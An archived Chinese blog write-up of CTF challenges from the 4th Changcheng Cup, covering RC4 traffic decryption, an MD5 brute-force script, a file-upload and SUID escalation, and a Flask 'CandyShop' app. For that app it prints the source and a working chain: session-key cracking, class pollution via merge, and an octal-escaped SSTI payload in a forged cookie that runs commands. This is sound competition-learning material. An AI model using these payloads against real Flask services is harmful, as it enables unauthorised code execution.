---
title: 第四届“长城杯”网络安全大赛
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2024/09/10/%E7%AC%AC%E5%9B%9B%E5%B1%8A%E2%80%9C%E9%95%BF%E5%9F%8E%E6%9D%AF%E2%80%9D%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E5%A4%A7%E8%B5%9B
published_at: '2024-09-10'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:f6598f9613093213b323699122ac0827daf6c878d5e0424e4be24eaa353db266
---

> **原文标题**：第四届“长城杯”网络安全大赛
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2024/09/10/%E7%AC%AC%E5%9B%9B%E5%B1%8A%E2%80%9C%E9%95%BF%E5%9F%8E%E6%9D%AF%E2%80%9D%E7%BD%91%E7%BB%9C%E5%AE%89%E5%85%A8%E5%A4%A7%E8%B5%9B>
> **发布日期**：2024-09-10 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

和星盟的师傅一起打的比赛，好耶。

## MISC

### BrickGame

玩游戏就行，帮所有动物配对。

![img](http://fffffilm.top/2024/09/10/,%EF%BF%BDJ%1C%7F%EF%BF%BDo%1DQ%DC%89h'%5B/JRRQ@%25M%7DGV_6HJ80CT%5B8L.png)

### 漏洞探踪，流量解密

**题目内容：**

**网站遭遇异常攻击，通过日志与流量锁定攻击来源，阶段二的压缩包密码是攻击来源ip地址，比如127.0.0.1，对捕获的数据包进行解密，识别加密算法并还原flag。flag格式为flag:{xxxxx}**

有两部分，要求第一部分拿到攻击者ip作为密码解压压缩包。没找到。。队友直接爆破了，orz

![image-20240908143735135](./images/01.webp)

看http流看一遍

发现是rc4加密

![image-20240908144117742](./images/02.webp)

找到一些敏感信息。

![image-20240908144152768](./images/03.webp)

拿到

> key：bdb8e21eace81d5fd21ca445ccb35071
>
> raw：bdb8e21eace81d5fd21ca445ccb350715a76f6751576dbe1af49328aa1d2d2bea16ef62afa3a7c616dbdb8e21eace81d5fd21ca445ccb35071

发现raw是由两个key包裹起来的数据

拿出独立部分：`5a76f6751576dbe1af49328aa1d2d2bea16ef62afa3a7c616d`

对flag{进行rc4加密发现前面是一样。

![image-20240908144415703](./images/04.webp)

解rc4拿到flag。

![image-20240908144512828](./images/05.webp)

### 最安全的加密方式

CTF-NetA梭一遍拿到一个加密压缩包。并且找到了密码

![img](./images/06.webp)

压缩包里面的flag.txt是一堆md5

![image-20240908145036212](./images/07.png)

试了一下，发现前面四行分别是f l a g的md5值。那让GPT写个爆破脚本就好了

```python
import hashlib

# 读取 flag.txt 中的 MD5 哈希值，每个哈希值一行
with open('flag.txt', 'r') as file:
    hashes = [line.strip() for line in file]

# 定义爆破函数
def brute_force_md5(hash_value):
    for i in range(128):  # 遍历所有ASCII字符（0-127）
        char = chr(i)
        md5_value = hashlib.md5(char.encode()).hexdigest()
        if md5_value == hash_value:
            return char
    return None

# 存储拼接后的结果
result_string = ""

# 对每个哈希值进行爆破并拼接结果
for hash_value in hashes:
    result = brute_force_md5(hash_value)
    if result:
        result_string += result
    else:
        print(f'Hash: {hash_value} -> No match found.')

# 输出拼接后的字符串
print(f'Resulting string: {result_string}')
```

![image-20240908145116557](./images/08.webp)

## WEB

### SQLUP

一开始是一个登录框

![image-20240908145229692](./images/09.webp)

注了半天没注出来，结果队友告诉我爆破出来了。

> admin
>
> 0

登录进去之后，发现有个文件上传，限制了上传文件名字不能含有’p’。上传.htaccess成功绕过。

![image-20240908145457050](./images/10.webp)

读取flag不成功，需要root权限才能读取。查看suid后发现tac命令可以。

![image-20240908145544949](./images/11.webp)

### CandyShop

这题是赛后写的，比赛时一直没想着爆破key（铸币了

```python
import datetime
from flask import Flask, render_template, render_template_string, request, redirect, url_for, session, make_response
from wtforms import StringField, PasswordField, SubmitField
from wtforms.validators import DataRequired, Length
from flask_wtf import FlaskForm
import re

app = Flask(__name__)

app.config['SECRET_KEY'] = 'xxxxxxx'

class RegistrationForm(FlaskForm):
    username = StringField('Username', validators=[DataRequired(), Length(min=2, max=20)])
    password = PasswordField('Password', validators=[DataRequired(), Length(min=6, max=20)])
    submit = SubmitField('Register')

class LoginForm(FlaskForm):
    username = StringField('Username', validators=[DataRequired(), Length(min=2, max=20)])
    password = PasswordField('Password', validators=[DataRequired(), Length(min=6, max=20)])
    submit = SubmitField('Login')

class Candy:
    def __init__(self, name, image):
        self.name = name
        self.image = image

class User:
    def __init__(self, username, password):
        self.username = username
        self.password = password

    def verify_password(self, username, password):
        return (self.username==username) & (self.password==password)

class Admin:
    def __init__(self):
        self.username = ""
        self.identity = ""

def sanitize_inventory_sold(value):
    return re.sub(r'[a-zA-Z_]', '', str(value))
def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

candies = [Candy(name="Lollipop", image="images/candy1.jpg"),
    Candy(name="Chocolate Bar", image="images/candy2.jpg"),
    Candy(name="Gummy Bears", image="images/candy3.jpg")
]
users = []
admin_user = []
@app.route('/register', methods=['GET', 'POST'])
def register():
    form = RegistrationForm()
    if form.validate_on_submit():
        user = User(username=form.username.data, password=form.password.data)
        users.append(user)
        return redirect(url_for('login'))

    return render_template('register.html', form=form)

@app.route('/login', methods=['GET', 'POST'])
def login():
    form = LoginForm()
    if form.validate_on_submit():
        for u in users:
            if u.verify_password(form.username.data, form.password.data):
                session['username'] = form.username.data
                session['identity'] = "guest"
                return redirect(url_for('home'))

    return render_template('login.html', form=form)

inventory = 500
sold = 0
@app.route('/home', methods=['GET', 'POST'])
def home():
    global inventory, sold
    message = None
    username = session.get('username')
    identity = session.get('identity')

    if not username:
        return redirect(url_for('register'))

    if sold >= 10 and sold < 500:
        sold = 0
        inventory = 500
        message = "But you have bought too many candies!"
        return render_template('home.html', inventory=inventory, sold=sold, message=message, candies=candies)

    if request.method == 'POST':
        action = request.form.get('action')
        if action == "buy_candy":
            if inventory > 0:
                inventory -= 3
                sold += 3
            if inventory == 0:
                message = "All candies are sold out!"
            if sold >= 500:
                with open('secret.txt', 'r') as file:
                    message = file.read()

    return render_template('home.html', inventory=inventory, sold=sold, message=message, candies=candies)

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    username = session.get('username')
    identity = session.get('identity')
    if not username or identity != 'admin':
        return redirect(url_for('register'))
    admin = Admin()
    merge(session,admin)
    admin_user.append(admin)
    return render_template('admin.html', view='index')

@app.route('/admin/view_candies', methods=['GET', 'POST'])
def view_candies():
    username = session.get('username')
    identity = session.get('identity')
    if not username or identity != 'admin':
        return redirect(url_for('register'))
    return render_template('admin.html', view='candies', candies=candies)

@app.route('/admin/add_candy', methods=['GET', 'POST'])
def add_candy():
    username = session.get('username')
    identity = session.get('identity')
    if not username or identity != 'admin':
        return redirect(url_for('register'))
    candy_name = request.form.get('name')
    candy_image = request.form.get('image')
    if candy_name and candy_image:
        new_candy = Candy(name=candy_name, image=candy_image)
        candies.append(new_candy)
    return render_template('admin.html', view='add_candy')

@app.route('/admin/view_inventory', methods=['GET', 'POST'])
def view_inventory():
    username = session.get('username')
    identity = session.get('identity')
    if not username or identity != 'admin':
        return redirect(url_for('register'))
    inventory_value = sanitize_inventory_sold(inventory)
    sold_value = sanitize_inventory_sold(sold)
    return render_template_string("商店库存:" + inventory_value + "已售出" + sold_value)

@app.route('/admin/add_inventory', methods=['GET', 'POST'])
def add_inventory():
    global inventory
    username = session.get('username')
    identity = session.get('identity')
    if not username or identity != 'admin':
        return redirect(url_for('register'))
    if request.form.get('add'):
        num = request.form.get('add')
        inventory += int(num)
    return render_template('admin.html', view='add_inventory')

@app.route('/')
def index():
    return render_template('index.html')

if __name__ == '__main__':
    app.run(debug=False, host='0.0.0.0', port=1337)
```

~~估计是原型链污染sold，但是不知道拿到admin用户。还是太菜了~~

爆破session拿到key：`a123456`，（这里是赛后爆的

![image-20240909133710578](./images/12.webp)

之后污染sold得到hint,flag在/tmp/…/…/…/flag

发现/admin/view_inventory路由存在ssti

> ```python
> >@app.route('/admin/view_inventory', methods=['GET', 'POST'])
> >def view_inventory():
>    username = session.get('username')
>    identity = session.get('identity')
>    if not username or identity != 'admin':
>        return redirect(url_for('register'))
>    inventory_value = sanitize_inventory_sold(inventory)
>    sold_value = sanitize_inventory_sold(sold)
>    return render_template_string("商店库存:" + inventory_value + "已售出" + sold_value)
> ```

小demo

```python
from flask import Flask, render_template, render_template_string, request, redirect, url_for, session, make_response
import re

app = Flask(__name__)

app.config['SECRET_KEY'] = 'a123456'

class Admin:
    def __init__(self):
        self.username = ""
        self.identity = ""
def sanitize_inventory_sold(value):
    return re.sub(r'[a-zA-Z_]', '', str(value))

def merge(src, dst):
    for k, v in src.items():
        if hasattr(dst, '__getitem__'):
            if dst.get(k) and type(v) == dict:
                merge(v, dst.get(k))
            else:
                dst[k] = v
        elif hasattr(dst, k) and type(v) == dict:
            merge(v, getattr(dst, k))
        else:
            setattr(dst, k, v)

sold=0
inventory = 500

@app.route('/admin', methods=['GET', 'POST'])
def admin():
    global sold
    global inventory
    admin = Admin()
    merge(session, admin)

    inventory_value = sanitize_inventory_sold(inventory)
    sold_value = sanitize_inventory_sold(sold)
    return render_template_string("商店库存:" + inventory_value + "已售出" + sold_value)

if __name__ == '__main__':
    app.run(debug=False, host='0.0.0.0', port=1337)
```

成功

`python3 flask_session_cookie_manager3.py encode -s a123456 -t "{'__init__':{'__globals__':{'inventory':'{{7*7}}'}}}"`

![image-20240909133543256](./images/13.webp)

而且有一个waf

```python
def sanitize_inventory_sold(value):
    return re.sub(r'[a-zA-Z_]', '', str(value))
```

8进制绕过就好了。

```python
input = '__import__("os").popen("whoami").read()'
print("\\'", end="")
for letter in input:
#print(hex(ord(letter)).replace("0x", r"\x"), end="")
#print(hex(ord(letter)).replace("0x", r"\u00"), end="")
    print(oct(ord(letter)).replace("0o", "\\\\"), end="")
print("\\'")
```

我本机的payload`{{''['__class__']['__bases__'][0]['__subclasses__']()[219]['__init__']['__globals__']['__builtins__']['eval']('__import__("os").popen("whoami").read()')}}`

```
flask-unsign --sign --cookie "{'username':'aaa','identity':'asd','__init__':{'__globals__':{'sold':'{{\'\'[\'\\137\\137\\143\\154\\141\\163\\163\\137\\137\'][\'\\137\\137\\142\\141\\163\\145\\163\\137\\137\'][0][\'\\137\\137\\163\\165\\142\\143\\154\\141\\163\\163\\145\\163\\137\\137\']()[219][\'\\137\\137\\151\\156\\151\\164\\137\\137\'][\'\\137\\137\\147\\154\\157\\142\\141\\154\\163\\137\\137\'][\'\\137\\137\\142\\165\\151\\154\\164\\151\\156\\163\\137\\137\'][\'\\145\\166\\141\\154\'](\'\\137\\137\\151\\155\\160\\157\\162\\164\\137\\137\\050\\042\\157\\163\\042\\051\\056\\160\\157\\160\\145\\156\\050\\042\\167\\150\\157\\141\\155\\151\\042\\051\\056\\162\\145\\141\\144\\050\\051\')}}'}}}" --secret 'a123456'
```

![image-20240910140455138](./images/14.webp)

成功rce

![image-20240910140524556](./images/15.webp)
